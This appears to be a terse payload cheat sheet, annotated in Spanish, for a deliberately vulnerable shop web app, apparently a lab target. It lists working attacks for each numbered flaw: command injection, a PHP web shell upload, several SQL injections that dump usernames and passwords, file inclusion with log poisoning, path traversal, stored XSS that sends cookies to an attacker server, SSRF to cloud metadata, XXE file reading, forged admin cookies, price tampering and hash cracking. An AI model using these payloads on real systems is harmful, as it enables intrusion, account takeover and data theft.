## V-01 CMDi
/api/ping.php?host=127.0.0.1;id
/api/ping.php?host=127.0.0.1|whoami

## V-02 Upload RCE
echo '<?php system($_GET["c"]); ?>' > s.php   (subir) -> /uploads/s.php?c=id

## V-03 Login SQLi
user: admin' -- -
pass: x
-> también: ' OR 1=1 -- -

## V-04 UNION SQLi
/product.php?id=0 UNION SELECT 1,username,password,api_token,role,7 FROM users
/product.php?id=-1 UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3,4,5,6 FROM users

## V-05 LFI + poisoning
/index.php?page=/etc/passwd
/index.php?page=php://filter/convert.base64-encode/resource=include/config.php
veneno: username = <?php system($_GET['c']);?>  con X-Forwarded-For: <?php system($_GET['c']);?>
/index.php?page=logs/app.log&c=id

## V-06 / V-07 Traversal (filtro de una pasada)
/download.php?file=....//....//....//etc/passwd
/admin/backup.php?file=....//....//include/config.php

## V-08 SQLi search (error-based)
/search.php?q=%' AND extractvalue(1,concat(0x7e,version()))-- -
/search.php?q=x' UNION SELECT 1,username,password FROM users-- -

## V-09 / V-10 Stored XSS
comentario: <img src=x onerror=alert(document.cookie)>
bio:        <script>fetch('//tu-vps/?c='+document.cookie)</script>

## V-12 DOM XSS
/#q=<img src=x onerror=alert(1)>

## V-15 -> /admin
/profile.php?id=1&admin=1     (o setear cookie is_admin=1 por consola)

## V-22 remember forjable
echo -n 'admin:admin' | base64   -> YWRtaW46YWRtaW4=
Cookie: remember=YWRtaW46YWRtaW4=

## V-25 SSRF
/api/ssrf.php?url=http://127.0.0.1:8080/server-status
/api/ssrf.php?url=file:///etc/passwd
/api/ssrf.php?url=http://169.254.169.254/latest/meta-data/  (si es cloud)

## V-26 XXE
POST /api/import.php  xml=
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r><n>&x;</n></r>

## V-27 ORDER BY SQLi ciega
/api/products.php?sort=(SELECT+SLEEP(3))
/api/products.php?sort=name,(SELECT+1+FROM+(SELECT+SLEEP(3))a)

## V-31 Manipulación de precio
En /checkout.php cambiar price[]=229.00 por 0.01, o qty[]=-5,
o aplicar coupon=VULN10 varias veces.

## V-32 Escalada en registro
POST /register.php  role=admin

## V-17 / V-21
curl -s https://HOST/backup/vulnshop.sql
hashcat -m 0 hashes.txt rockyou.txt
